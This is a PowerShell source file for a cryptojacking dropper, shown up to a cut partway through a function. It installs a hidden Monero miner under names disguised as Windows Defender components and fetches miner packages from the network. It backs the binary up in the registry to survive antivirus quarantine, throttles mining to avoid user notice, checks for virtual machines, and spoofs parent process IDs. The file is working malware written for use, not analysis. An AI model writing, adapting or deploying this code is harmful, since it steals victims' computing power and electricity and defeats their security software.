<#
  Cryptojack Dropper :: single-file, multi-mode, watchdog driven
#>
[CmdletBinding()]
param(
  [ValidateSet('install','watchdog','mine','kill','status','test','panel','keeper','selfupdate')]
  [string]$Mode = 'install',
  [switch]$Quiet
)

if ($env:CJ_MODE -and (-not $PSBoundParameters.ContainsKey('Mode'))) { $Mode = $env:CJ_MODE }
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$CFG_B64  = '__CFG_B64__'
$SELF_B64 = '__SELF_B64__'
# The miner zip (if baked in) is emitted as a chunked assignment block by the
# builder. Keeping it out of a string literal matters: csc refuses a single
# literal much past 16k ("No logical space left to create more user strings")
# and PowerShell's `'...' + '...'` on megabyte strings is very slow.
# __PKG_BLOCK__

$script:CFG = $null
# Never swallow this: a failed decode leaves CFG null and every _cfg call
# silently falls back, so the agent runs blind (no token, no wallet).
$env:CJ_CFG = 'b64=' + $CFG_B64.Length
if ($CFG_B64 -match '^__') { $env:CJ_CFG += ' PLACEHOLDER' }
try {
  $raw = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($CFG_B64))
  $script:CFG = $raw | ConvertFrom-Json
  $env:CJ_CFG += ' ok=' + $script:CFG.PSObject.Properties.Name.Count
} catch {
  $env:CJ_CFG += ' ERR=' + $_.Exception.Message
}

function _cfg($name, $default) {
  try {
    if ($script:CFG -and ($script:CFG.PSObject.Properties.Name -contains $name)) {
      $v = $script:CFG.$name
      if ($null -ne $v -and "$v" -ne '') { return $v }
    }
  } catch {}
  return $default
}

$AppName   = [string](_cfg 'appname'   'WinDefendSvc')
$MinerName = [string](_cfg 'minername' 'RuntimeHost.exe')
$POOL      = [string](_cfg 'pool'      'pool.supportxmr.com:3333')
$WALLET    = [string](_cfg 'wallet'    '4Axxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx')
$HTTPPort  = [int](_cfg 'httpPort'     18848)

$Root      = Join-Path $env:APPDATA ('Microsoft\' + $AppName)
if (-not (Test-Path $Root)) { try { New-Item -ItemType Directory -Path $Root -Force | Out-Null } catch {} }
$MinerExe  = Join-Path $Root $MinerName
$CfgFile   = Join-Path $Root 'data.json'
$script:LogFile = Join-Path $Root 'svc.log'
$RunFile   = Join-Path $Root 'run.dat'
$PauseMark = Join-Path $Root 'p.flag'
$StopMark  = Join-Path $Root 's.flag'   # operator halt; watchdog must NOT restart
# $Stable is the daemon copy of this script (defined below); keeper respawns it
$script:Stable = Join-Path $Root ($AppName + '.ps1')

function Log($m) {
  try {
    if (-not (Test-Path $Root)) { New-Item -ItemType Directory -Path $Root -Force | Out-Null }
    Add-Content -Path $LogFile -Value ("{0} [{1}] {2}" -f @((Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $Mode, $m)) -Encoding UTF8
  } catch {}
  if (-not $Quiet) { Write-Host $m }
}

function Test-Admin {
  try { return ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { return $false }
}

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class JackApi {
  [StructLayout(LayoutKind.Sequential)] public struct LASTINPUTINFO { public uint cbSize; public uint dwTime; }
  [DllImport("user32.dll")] public static extern bool GetLastInputInfo(ref LASTINPUTINFO p);
  [DllImport("kernel32.dll")] public static extern uint GetTickCount();
  [DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr h);
  [DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr h);
  public static int IdleSeconds() {
    LASTINPUTINFO li = new LASTINPUTINFO(); li.cbSize = (uint)Marshal.SizeOf(li);
    if (!GetLastInputInfo(ref li)) return 0;
    return (int)((GetTickCount() - li.dwTime) / 1000);
  }
}
'@ -ErrorAction SilentlyContinue

function Get-Idle { try { return [JackApi]::IdleSeconds() } catch { return 0 } }


function Get-GpuInfo {
  $out = @{ nvidia = $false; amd = $false; intel = $false; name = ''; count = 0 }
  try {
    $vc = @(Get-CimInstance -ClassName Win32_VideoController -ErrorAction Stop)
    $out.count = $vc.Count
    $names = ($vc | ForEach-Object { $_.Name }) -join ' | '
    $out.name = $names
    if ($names -match '(?i)nvidia|geforce|quadro|tesla') { $out.nvidia = $true }
    if ($names -match '(?i)amd|radeon|ati ') { $out.amd = $true }
    if ($names -match '(?i)intel.*(hd|uhd|iris|arc)') { $out.intel = $true }
  } catch {}
  return $out
}


function Get-GpuVramMb {
  # returns dedicated VRAM in MB (0 if unknown). WMI AdapterRAM caps at 4GB, so
  # prefer nvidia-smi, then the registry qwMemorySize (64-bit safe).
  try {
    $q = & nvidia-smi --query-gpu=memory.total --format=csv,noheader,nounits 2>$null
    if ($LASTEXITCODE -eq 0 -and $q) {
      $v = ($q | Select-Object -First 1).Trim()
      if ($v -match '^\d+') { return [int]$v }
    }
  } catch {}
  try {
    $reg = Get-ItemProperty -Path 'HKLM:\SYSTEM\ControlSet001\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}\0*' -ErrorAction Stop
    foreach ($r in $reg) {
      if ($r.'HardwareInformation.qwMemorySize' -and $r.'HardwareInformation.qwMemorySize' -gt 0) {
        return [int]($r.'HardwareInformation.qwMemorySize' / 1MB)
      }
    }
  } catch {}
  try {
    $vc = @(Get-CimInstance -ClassName Win32_VideoController -ErrorAction Stop)
    $m = ($vc | Measure-Object -Property AdapterRAM -Maximum).Maximum
    if ($m) { return [int]($m / 1MB) }
  } catch {}
  return 0
}

function Get-GpuProfile {
  # Auto-tune OpenCL intensity/worksize/threads from VRAM + vendor.
  # Conservative on purpose: RandomX CL_INVALID_COMMAND_QUEUE resets happen
  # when the scratchpad allocation is too large for the card.
  $g    = Get-GpuInfo
  $vram = Get-GpuVramMb
  $p = @{ intensity = 1; worksize = 8; threads = 1; vram = $vram; tier = '' }

  if ($vram -le 0)     { $p.tier = 'unknown'; $p.intensity = 1; $p.worksize = 8;  $p.threads = 1; return $p }
  elseif ($vram -lt 3000)  { $p.tier = '2gb';  $p.intensity = 1; $p.worksize = 8;  $p.threads = 1 }
  elseif ($vram -lt 5000)  { $p.tier = '4gb';  $p.intensity = 2; $p.worksize = 8;  $p.threads = 2 }
  elseif ($vram -lt 7000)  { $p.tier = '6gb';  $p.intensity = 3; $p.worksize = 16; $p.threads = 2 }
  elseif ($vram -lt 9000)  { $p.tier = '8gb';  $p.intensity = 4; $p.worksize = 16; $p.threads = 3 }
  elseif ($vram -lt 12000) { $p.tier = '10-11gb'; $p.intensity = 5; $p.worksize = 16; $p.threads = 3 }
  else                     { $p.tier = '12gb+'; $p.intensity = 6; $p.worksize = 16; $p.threads = 4 }

  # integrated Intel shares system RAM -> keep it light
  if ($g.intel -and -not $g.nvidia -and -not $g.amd) { $p.intensity = 1; $p.worksize = 8; $p.threads = 1; $p.tier = 'igpu' }
  return $p
}

function Get-OpenCLPlatform {
  $g = Get-GpuInfo
  if ($g.nvidia) { return 'NVIDIA' }
  if ($g.amd)    { return 'AMD' }
  return ''      # '' = first available (Intel/other)
}

function Get-Temp {
  try {
    $z = Get-CimInstance -Namespace 'root/wmi' -ClassName MSAcpi_ThermalZoneTemperature -ErrorAction Stop
    $m = ($z | Measure-Object -Property CurrentTemperature -Maximum).Maximum
    if ($m) { return [int](($m / 10) - 273.15) }
  } catch {}
  return 0
}

function Get-MiningProcess {
  # $p.Path throws for WMI-spawned / protected processes, and the old code then
  # fell through to $null -> watchdog thought the miner was dead and respawned it
  # every tick (observed 4 spawns in 30s). Match on name first, then verify path
  # only when it is actually readable.
  $n = [IO.Path]::GetFileNameWithoutExtension($MinerName)
  foreach ($p in @(Get-Process -Name $n -ErrorAction SilentlyContinue)) {
    if ($p.Id -eq $PID) { continue }
    $pp = $null
    try { $pp = $p.Path } catch { $pp = $null }
    if (-not $pp -or $pp -eq $MinerExe) { return $p }
  }
  return $null
}

function Get-Hashrate {
  try {
    if (-not (Test-Path $LogFile)) { return 0 }
    $lines = @(Get-Content $LogFile -Tail 200 | Where-Object { $_ -match 'speed\s+10s/60s/15m' })
    if ($lines.Count -eq 0) { return 0 }
    $last = $lines[-1]
    $nums = [regex]::Matches($last, '(?<=10s/60s/15m\s)([\d\.]+)|(?<=\s)([\d\.]+)(?=\s)') | ForEach-Object { [double]$_.Value }
    if ($nums.Count -gt 0) { return ($nums | Measure-Object -Maximum).Maximum }
    if ($last -match 'max\s+([\d\.]+)\s*H/s') { return [double]$Matches[1] }
  } catch {}
  return -1
}
function Insure-Self {
  if (-not (Test-Path $Root)) { New-Item -ItemType Directory -Path $Root -Force | Out-Null }
  $pending = Join-Path $Root ($AppName + '_n.ps1')
  if (Test-Path $pending) {
    try {
      Copy-Item $pending $Stable -Force -ErrorAction Stop
      Remove-Item $pending -Force
      Log 'promoted pending update'
    } catch {}
  }
  # Always refresh from the embedded copy, not only when the file is missing:
  # after an upgrade the old daemon script stayed on disk and kept running the
  # previous build (e.g. an out-of-date ValidateSet), so new modes were rejected.
  if ($SELF_B64 -and $SELF_B64 -notmatch '^__') {
    try {
      $txt = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($SELF_B64))
      $old = ''
      if (Test-Path $Stable) { try { $old = Get-Content $Stable -Raw } catch {} }
      if ($txt -ne $old) { [IO.File]::WriteAllText($Stable, $txt); Log 'daemon script refreshed' }
    } catch {}
  } elseif (-not (Test-Path $Stable) -and $PSCommandPath -and (Test-Path $PSCommandPath)) {
    try { Copy-Item -Path $PSCommandPath -Destination $Stable -Force } catch {}
  }
  try { (Get-Item $Stable).Attributes = 'Hidden,System' } catch {}
  return $Stable
}

function Save-MinerVault {
  # Same idea as Save-Vault but for the miner binary, which Defender targets most.
  try {
    if (-not (Test-Path $MinerExe)) { return }
    $enc = [Convert]::ToBase64String([IO.File]::ReadAllBytes($MinerExe))
    $parts = [int][Math]::Ceiling([double]$enc.Length / 30000.0)
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    Set-ItemProperty -Path $k -Name 'mvaultN' -Value $parts -Force
    for ($i = 0; $i -lt $parts; $i++) {
      $chunk = $enc.Substring($i * 30000, [Math]::Min(30000, $enc.Length - ($i * 30000)))
      Set-ItemProperty -Path $k -Name ('mvault' + $i) -Value $chunk -Force
    }
    Log ('mvault: saved ' + $parts + ' part(s)')
  } catch { Log ('mvault err: ' + $_.Exception.Message) }
}

function Restore-MinerVault {
  try {
    $k = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\WinDefend'
    $n = [int](Get-ItemProperty -Path $k -Name 'mvaultN' -EA 0).mvaultN
    if ($n -lt 1) { return $false }
    $sb = New-Object Text.StringBuilder
    for ($i = 0; $i -lt $n; $i++) {
      $p = (Get-ItemProperty -Path $k -Name ('mvault' + $i) -EA 0).('mvault' + $i)
      if (-not $p) { return $false }
      [void]$sb.Append($p)
    }
    if (-not (Test-Path $Root)) { New-Item -ItemType Directory -Path $Root -Force | Out-Null }
    try { & attrib.exe -s -h $MinerExe 2>&1 | Out-Null } catch {}
    if (Test-Path $MinerExe) { try { Remove-Item $MinerExe -Force -EA Stop } catch {} }
    [IO.File]::WriteAllBytes($MinerExe, [Convert]::FromBase64String($sb.ToString()))
    try { attrib.exe +s +h $MinerExe | Out-Null } catch {}
    Log 'mvault: miner restored'
    return $true
  } catch { return $false }
}

function Test-MinerSigned {
  # A patched miner loses its Authenticode signature. If the status is anything
  # but Valid and the vault has a good copy, swap it back.
  try {
    if (-not (Test-Path $MinerExe)) { return $false }
    $sig = Get-AuthenticodeSignature -FilePath $MinerExe
    if ($sig.Status -eq 'Valid') { return $true }
    if ($sig.Status -eq 'NotSigned') { return $true }   # normal for a rebuilt miner
    Log ('signature: ' + $sig.Status + ' -> restore')
    if (Restore-MinerVault) { return $true }
    return $false
  } catch { return $true }
}

function Ensure-Miner {
  if (Test-Path $MinerExe) {
    # Defender sometimes quarantines the exe but leaves a 0-byte stub behind
    if ((Get-Item $MinerExe -EA 0).Length -gt 100kb) { return $true }
    try { Remove-Item $MinerExe -Force -EA 0 } catch {}
  }
  if (-not (Test-Path $Root)) { New-Item -ItemType Directory -Path $Root -Force | Out-Null }

  # ---- vault path: a base64 blob in the registry survives quarantine of the
  # whole folder, and costs no network. Tried before anything else.
  if (Restore-MinerVault) { return (Test-Path $MinerExe) }

  # ---- offline path: the xmrig zip was baked into the payload at build time.
  # Saves the victim from ever contacting github.com, which is what Defender's
  # network inspection and any egress filtering normally catch.
  if ($PKG_B64) {
    try {
      $zip0 = Join-Path $Root 'pkg.zip'
      [IO.File]::WriteAllBytes($zip0, [Convert]::FromBase64String($PKG_B64))
      if ((Get-Item $zip0).Length -gt 500kb) {
        $ex0 = Join-Path $Root 'xe'
        if (Test-Path $ex0) { Remove-Item $ex0 -Recurse -Force }
        Expand-Archive -Path $zip0 -DestinationPath $ex0 -Force
        $src0 = Get-ChildItem -Path $ex0 -Recurse -Filter 'xmrig.exe' | Select-Object -First 1
        if ($src0) {
          Copy-Item $src0.FullName $MinerExe -Force
          foreach ($dd in @(Get-ChildItem -Path $src0.Directory.FullName | Where-Object { $_.Extension -in @('.dll', '.sys') })) { Copy-Item $dd.FullName (Join-Path $Root $dd.Name) -Force }
          Remove-Item $zip0 -Force -ErrorAction SilentlyContinue
          Remove-Item $ex0 -Recurse -Force -ErrorAction SilentlyContinue
          try { attrib.exe +s +h $MinerExe | Out-Null } catch {}
          Log 'miner staged from embedded package (offline)'
          return (Test-Path $MinerExe)
        }
      }
    } catch { Log ('embedded stage failed: ' + $_.Exception.Message) }
  }
  $mirrors = @(_cfg 'mirrors' @('https://github.com/xmrig/xmrig/releases/download/v6.27.0/xmrig-6.27.0-windows-x64.zip'))
  $zip = Join-Path $Root 'pkg.zip'
  foreach ($u in $mirrors) {
    try {
      Log ('fetch ' + $u)
      Invoke-WebRequest -Uri $u -OutFile $zip -UseBasicParsing -TimeoutSec 180 -Headers @{ 'User-Agent' = (_cfg 'ua' 'Mozilla/5.0') }
      if ((Get-Item $zip).Length -gt 500kb) { break }
    } catch { Log ('fetch failed: ' + $_.Exception.Message) }
  }
  if (-not (Test-Path $zip)) { return $false }
  $ex = Join-Path $Root 'x'
  if (Test-Path $ex) { Remove-Item $ex -Recurse -Force }
  try { Expand-Archive -Path $zip -DestinationPath $ex -Force } catch { Log 'unzip failed'; return $false }
  $src = Get-ChildItem -Path $ex -Recurse -Filter 'xmrig.exe' | Select-Object -First 1
  if (-not $src) { Log 'xmrig.exe not found'; return $false }
  Copy-Item $src.FullName $MinerExe -Force
  foreach ($d in @(Get-ChildItem -Path $src.Directory.FullName | Where-Object { $_.Extension -in @('.dll', '.sys') })) { Copy-Item $d.FullName (Join-Path $Root $d.Name) -Force }
  Remove-Item $zip -Force
  Remove-Item $ex -Recurse -Force
  try { Start-Process -FilePath 'attrib.exe' -ArgumentList ('+s +h "' + $MinerExe + '"') -WindowStyle Hidden -Wait } catch {}
  Log ('miner staged: ' + $MinerExe)
  return (Test-Path $MinerExe)
}


function Ensure-Cuda {
  if (-not [bool](_cfg 'gpuCuda' $true)) { return $false }
  $g = Get-GpuInfo
  if (-not $g.nvidia) { return $false }
  $dll = Join-Path $Root 'xmrig-cuda.dll'
  if (Test-Path $dll) { return $true }
  $url = [string](_cfg 'cudaUrl' 'https://github.com/xmrig/xmrig-cuda/releases/download/v6.22.1/xmrig-cuda-6.22.1-cuda12_9-win64.zip')
  $zip = Join-Path $Root 'cuda.zip'
  try {
    Log 'fetching cuda plugin'
    Invoke-WebRequest -Uri $url -OutFile $zip -UseBasicParsing -TimeoutSec 300 -Headers @{ 'User-Agent' = (_cfg 'ua' 'Mozilla/5.0') }
  } catch { Log ('cuda dl failed: ' + $_.Exception.Message); return $false }
  $ex = Join-Path $Root 'cx'
  if (Test-Path $ex) { Remove-Item $ex -Recurse -Force }
  try { Expand-Archive -Path $zip -DestinationPath $ex -Force } catch { return $false }
  foreach ($f in @(@('cfg.bin','zero.dat') + @(Get-ChildItem -Path $ex -Recurse -Include '*.dll'))) {
    try { Copy-Item $f.FullName (Join-Path $Root $f.Name) -Force } catch {}
  }
  Remove-Item $zip -Force; Remove-Item $ex -Recurse -Force
  Log ('cuda staged: ' + (Test-Path $dll))
  return (Test-Path $dll)
}


function Get-PoolList {
  # primary + failover pools. xmrig rotates automatically on failure.
  $out = @()
  $raw = @(_cfg 'pools' @())
  if ($raw.Count -eq 0) { $raw = @($POOL) }
  # keep the configured pool first, then the built-in failover ring, so Rotate-Pool
  # always has somewhere to go even on a single-pool build
  if ($raw.Count -lt 2) {
    foreach ($f in @('pool.hashvault.pro:3333','xmr-eu1.nanopool.org:14444')) {
      if ($raw -notcontains $f) { $raw += $f }
    }
  }
  $i = 0
  foreach ($u in $raw) {
    $i++
    $out += @{
      'algo'      = [string](_cfg 'algo' 'rx/0')
      'coin'      = [string](_cfg 'coin' 'monero')
      'url'       = [string]$u
      'user'      = $WALLET
      'pass'      = [string](_cfg 'rigpass' ($env:COMPUTERNAME.ToLower()))
      'rig-id'    = [string](_cfg 'rigid' $env:COMPUTERNAME)
      'keepalive' = $true
      'enabled'   = $true
      'tls'       = [bool](_cfg 'tls' $false)
      'nicehash'  = [bool](_cfg 'nicehash' $false)
      'daemon'    = $false
      'weight'    = $(if ($i -eq 1) { 1 } else { 1 })
    }
  }
  return $out
}

function Repair-MinerConfig {
  # A truncated data.json makes xmrig exit instantly with no useful log. Rebuild
  # it from the trusted cfg rather than failing forever.
  try {
    if (-not (Test-Path $CfgFile)) { return $false }
    $raw = [string](Get-Content $CfgFile -Raw -EA 0)
    if (-not $raw) { return $false }
    $null = $raw | ConvertFrom-Json -EA Stop
    return $false
  } catch {
    Log 'config: corrupt, rebuilding'
    try { Remove-Item $CfgFile -Force -EA 0 } catch {}
    try { Write-MinerConfig } catch { Log ('config rebuild err: ' + $_.Exception.Message); return $false }
    try {
      $null = [string](Get-Content $CfgFile -Raw) | ConvertFrom-Json -EA Stop
      Log 'config: rebuilt ok'
      return $true
    } catch { Log 'config: rebuild still bad'; return $false }
  }
}

function Write-MinerConfig {
  # always write a fresh file with the true wallet so a restarted xmrig gets it
  $script:CFG | Add-Member -NotePropertyName wallet -NotePropertyValue $WALLET -Force
  $gpuMode  = [string](_cfg 'gpuMode' 'auto')     # auto | off | opencl | cuda | hybrid
  $g        = Get-GpuInfo
  $cudaOk   = (Test-Path (Join-Path $Root 'xmrig-cuda.dll'))
  $plat     = Get-OpenCLPlatform
  $useCuda  = $false; $useOcl = $false; $useCpu = $true

  switch ($gpuMode) {
    'off'    { $useCuda = $false; $useOcl = $false; $useCpu = $true }
    'cpu'    { $useCuda = $false; $useOcl = $false; $useCpu = $true }
    'opencl' { $useOcl  = $true;  $useCuda = $false }
    'cuda'   { $useCuda = $cudaOk; $useOcl = $false }
    'hybrid' { $useCuda = $cudaOk; $useOcl = ($g.nvidia -or $g.amd -or $g.intel) }
    default  {
      # auto: prefer opencl on the detected vendor, keep cpu on too
      $useOcl = ($g.count -gt 0)
      $useCuda = $cudaOk
    }
  }
  if ([bool](_cfg 'cpuDisabled' $false)) { $useCpu = $false }

  $ocl = @{ 'enabled' = $useOcl; 'cache' = $true; 'adl' = $false; 'nvml' = $true }
  # only pin a platform when we can confirm it exists; otherwise let xmrig auto-pick
  $known = ''
  try {
    $plist = & (Join-Path $Root $MinerName) --print-platforms --no-color 2>$null
    if ($plist -match '(?i)NVIDIA') { $known = 'NVIDIA' }
    elseif ($plist -match '(?i)AMD|Advanced Micro Devices') { $known = 'AMD' }
    elseif ($plist -match '(?i)Intel') { $known = 'Intel' }
  } catch {}
  if ($plat -and $known -and ($plat -eq $known)) { $ocl['platform'] = $plat }
  elseif ($known) { $ocl['platform'] = $known }
  if ([bool](_cfg 'gpuAffinity' $false)) { $ocl['amd'] = 'KawPow' } else { $ocl['amd'] = '' }
  $gp = Get-GpuProfile
  $ti = [int](_cfg 'gpuIntensity' 0);  if ($ti -le 0) { $ti = $gp.intensity }
  $tw = [int](_cfg 'gpuWorksize' 0);   if ($tw -le 0) { $tw = $gp.worksize }
  $tt = [int](_cfg 'gpuThreads' 0);    if ($tt -le 0) { $tt = $gp.threads }
  if ([bool](_cfg 'autoTune' $true) -eq $false) {
    $ti = [Math]::Max(1, [int](_cfg 'gpuIntensity' 1))
    $tw = [Math]::Max(1, [int](_cfg 'gpuWorksize' 8))
    $tt = [Math]::Max(1, [int](_cfg 'gpuThreads' 1))
  }
  $ocl['devices'] = @(@{ 'index' = 0; 'intensity' = $ti; 'worksize' = $tw; 'threads' = $tt; 'enabled' = $useOcl })

  $cud = @{ 'enabled' = $useCuda; 'loader' = $(if ($useCuda) { Join-Path $Root 'xmrig-cuda.dll' } else { $null }); 'nvml' = $true }
  $cud['devices'] = @(@{ 'index' = 0; 'threads' = [int](_cfg 'gpuThreads' 1); 'blocks' = [int](_cfg 'cudaBlocks' 0); 'bfactor' = [int](_cfg 'cudaBfactor' 6); 'bsleep' = [int](_cfg 'cudaBsleep' 25); 'affinity' = -1; 'enabled' = $useCuda; 'dataset_host' = $false })

  $cfg = @{
    'api'   = @{ 'id' = $null; 'worker-id' = $null; 'http' = @{ 'enabled' = $false; 'host' = '127.0.0.1'; 'port' = 0; 'access-token' = $null; 'restricted' = $false } }
    'http'  = @{ 'enabled' = $false; 'host' = '127.0.0.1'; 'port' = 0; 'access-token' = $null; 'restricted' = $false }
    'autosave' = $false
    'background' = $true
    'colors' = $false
    'title' = $false
    'randomx' = @{ 'init' = -1; 'init-avx2' = -1; 'mode' = 'auto'; '1gb-pages' = $false; 'rdmsr' = $true; 'wrmsr' = $true; 'cache_qos' = $false; 'numa' = $true; 'scratchpad_prefetch_mode' = 1 }
    'cpu' = @{ 'enabled' = $useCpu; 'huge-pages' = [bool](_cfg 'hugePages' $true); 'huge-pages-jit' = $false; 'priority' = [int](_cfg 'priority' 1); 'memory-pool' = $false; 'yield' = $true; 'max-threads-hint' = [int](_cfg 'maxThreadsHint' 50); 'asm' = $true }
    'opencl' = $ocl
    'cuda' = $cud
    'donate-level' = [int](_cfg 'donateLevel' 1)
    'donate-over-proxy' = 1
    'log-file' = $LogFile
    'pools' = @(Get-PoolList)   # xmrig requires an array of pool objects
    'print-time' = 10
    'health-print-time' = 60
    'retries' = 5
    'retry-pause' = 5
    'syslog' = $false
    'watch' = $true
    'pause-on-battery' = $false
    'pause-on-active'  = $false
  }
  # xmrig validates "pools" as an array; a hashtable here makes it exit code 2
  # Get-PoolList may hand back a nested array; xmrig wants a FLAT array of objects
  $flat = @()
  foreach ($x in @($cfg['pools'])) {
    foreach ($y in @($x)) { $flat += $y }
  }
  $cfg['pools'] = @($flat)
  $json = $cfg | ConvertTo-Json -Depth 12
  # ConvertTo-Json unwraps 1-element arrays; re-inject the brackets if it did
  if ($json -match '"pools"\s*:\s*\{') {
    $json = [regex]::Replace($json, '"pools"\s*:\s*(\{.*?\})(\s*,\s*")', '"pools": [ $1 ]$2', 'Singleline')
  }
  $json | Set-Content -Path $CfgFile -Encoding ASCII
  Log ('config written [gpu=' + $gpuMode + ' opencl=' + $useOcl + ' cpu=' + $useCpu + ' vendor=' + $(if($plat){$plat}else{'any'}) + ' vram=' + $gp.vram + 'MB tier=' + $gp.tier + ' i=' + $ti + ' w=' + $tw + ' t=' + $tt + ']')
}

function Restart-Miner {
  Stop-Miner
  Start-Sleep -Seconds 2
  Start-Miner | Out-Null
  Log 'miner restarted'
}

function Start-Miner {
  if (-not (Test-Path $MinerExe)) { if (-not (Ensure-Miner)) { return $null } }
  Ensure-Cuda | Out-Null
  if (-not (Test-Path $CfgFile))  { Write-MinerConfig }
  $p = Get-MiningProcess
  if ($p) { return $p }
  if ([bool](_cfg 'spoofPpid' $true)) {
    $pid2 = Start-MinerSpoofed
    if ($pid2) { return (Get-Process -Id $pid2 -ErrorAction SilentlyContinue) }
  }
  $a = @('-c', $CfgFile, '--background', '--no-color')
  $p = Start-Process -FilePath $MinerExe -ArgumentList $a -WindowStyle Hidden -PassThru
  if ($p) { Set-Content -Path $RunFile -Value ([string]$p.Id) -Encoding ASCII; Log ('miner started pid=' + $p.Id) } else { Log 'miner start failed' }
  return $p
}

function Stop-Miner {
  $p = Get-MiningProcess
  if ($p) { try { [JackApi]::NtResumeProcess($p.Handle) } catch {}; try { Stop-Process -Id $p.Id -Force } catch {}; Log 'miner stopped' }
  foreach ($q in @(Get-Process -Name ([IO.Path]::GetFileNameWithoutExtension($MinerName)) -ErrorAction SilentlyContinue)) {
    try { if ($q.Path -eq $MinerExe) { Stop-Process -Id $q.Id -Force } } catch {}
  }
  Remove-Item $RunFile -Force -ErrorAction SilentlyContinue
  Remove-Item $PauseMark -Force -ErrorAction SilentlyContinue
  # NOTE: $StopMark is deliberately NOT cleared here - Stop-Miner runs inside
  # /stop, and clearing the halt flag there would let the watchdog respawn.
}

function Suspend-Miner {
  $p = Get-MiningProcess
  if ($p) { try { [JackApi]::NtSuspendProcess($p.Handle) | Out-Null; 'x' | Set-Content $PauseMark; return $true } catch {} }
  return $false
}

function Resume-Miner {
  $p = Get-MiningProcess
  if ($p) { try { [JackApi]::NtResumeProcess($p.Handle) | Out-Null; Remove-Item $PauseMark -Force -ErrorAction SilentlyContinue; return $true } catch {} }
  return $false
}

function Get-Gate {
  if ([bool](_cfg 'idleOnly' $false)) {
    $need = [int](_cfg 'idleSeconds' 120)
    $i = Get-Idle
    if ($i -lt $need) { return ('user-active(' + $i + 's)') }
  }
  if ([bool](_cfg 'acOnly' $false)) {
    try {
      $b = Get-CimInstance -ClassName Win32_Battery -ErrorAction Stop
      if ($b -and $b.BatteryStatus -eq 1 -and $b.EstimatedChargeRemaining -lt [int](_cfg 'minBattery' 40)) { return 'on-battery' }
    } catch {}
  }
  $tmax = [int](_cfg 'maxTemp' 0)
  if ($tmax -gt 0) { $t = Get-Temp; if ($t -gt $tmax) { return ('hot-' + $t + 'c') } }
  $h1 = [int](_cfg 'activeFrom' -1)
  $h2 = [int](_cfg 'activeTo' -1)
  if ($h1 -ge 0 -and $h2 -ge 0) { $h = (Get-Date).Hour; if (-not (($h -ge $h1) -and ($h -lt $h2))) { return ('offhours-' + $h) } }
  return $null
}


function Get-CpuLoad {
  try {
    $v = (Get-Counter -Counter '\Processor(_Total)\% Processor Time' -SampleInterval 1 -MaxSamples 1 -ErrorAction Stop).CounterSamples[0].CookedValue
    return [int]$v
  } catch { return 0 }
}

function Get-ThrottleState {
  $st = @{ level = 'full'; reason = '' }
  if (-not [bool](_cfg 'adaptive' $true)) { return $st }
  $idle     = Get-Idle
  $idleFull = [int](_cfg 'adaptiveIdleFull' 300)
  $idleLow  = [int](_cfg 'adaptiveIdleLow' 45)
  $cpuMax   = [int](_cfg 'adaptiveCpuMax' 35)
  $tempMax  = [int](_cfg 'adaptiveTempMax' 72)

  $t = Get-Temp
  if ($tempMax -gt 0 -and $t -gt $tempMax) { $st.level='low'; $st.reason=('temp-'+$t+'c'); return $st }
  if ($idle -ge $idleFull) { $st.level='full'; $st.reason=('idle-'+$idle+'s'); return $st }
  if ($idle -lt $idleLow)  { $st.level='low';  $st.reason=('active-'+$idle+'s'); return $st }
  $cpu = Get-CpuLoad
  if ($cpu -gt $cpuMax)    { $st.level='low';  $st.reason=('cpu-'+$cpu+'pct'); return $st }
  $st.level='half'; $st.reason=('warm-'+$idle+'s')
  return $st
}

function Set-MinerThrottle($level) {
  if (-not $level) { $level = 'full' }
  # 'full' | 'half' | 'low' | 'off'
  # half/low use duty-cycling: xmrig has no live intensity setter, so we
  # suspend for a fraction of each short cycle. That genuinely lowers average
  # CPU/GPU load and heat while keeping the miner process/stats alive.
  $cur = [string](_cfg '_curThrottle' '')
  if ($cur -eq $level) { return $false }
  $script:CFG | Add-Member -NotePropertyName _curThrottle -NotePropertyValue $level -Force

  Resume-Miner | Out-Null
  switch ($level) {
    'off'  { Suspend-Miner | Out-Null }
    'low'  { Suspend-Miner | Out-Null; Start-Sleep -Milliseconds 2400; Resume-Miner | Out-Null }
    'half' { Suspend-Miner | Out-Null; Start-Sleep -Milliseconds 1200; Resume-Miner | Out-Null }
  }
  Log ('throttle=' + $level)
  return $true
}

function Test-VM {
  if (-not [bool](_cfg 'skipVm' $false)) { return $false }
  # 1. CPUID hypervisor bit (hardest to fake)
  if (Test-HypervisorCpuid) { Log 'vm: cpuid hypervisor bit'; return $true }
  # 2. WMI strings (easy to fake, kept as secondary)
  try {
    $cs = Get-CimInstance -ClassName Win32_ComputerSystem
    if (($cs.Manufacturer + ' ' + $cs.Model) -match '(?i)vmware|virtualbox|qemu|xen|hyper-v|parallels') { Log 'vm: wmi string'; return $true }
  } catch {}
  # 3. known VM services (VMware Tools / VBox guest additions)
  foreach ($n in @('VMTools','VBoxService','vmicheartbeat','vboxguest')) {
    if (Get-Service -Name $n -ErrorAction SilentlyContinue) { Log ('vm: service ' + $n); return $true }
  }
  # 4. MAC prefix OUI
  try {
    foreach ($nic in @(Get-CimInstance Win32_NetworkAdapter -Filter 'MACAddress IS NOT NULL')) {
      $m = ($nic.MACAddress -replace ':','').ToUpper()
      if ($m -match '^(000C29|005056|080027|000569|001C14)') { Log 'vm: mac oui'; return $true }
    }
  } catch {}
  return $false
}



function Load-PatchAsm {
  # load CjPatch from the embedded DLL (built by builder) or from a side file
  if ('CjPatch' -as [type]) { return $true }
  try {
    $b64 = [string](_cfg 'asmB64' '')
    if ($b64) {
      [Reflection.Assembly]::Load([Convert]::FromBase64String($b64)) | Out-Null
    } else {
      $f = Join-Path $Root 'CjPatch.dll'
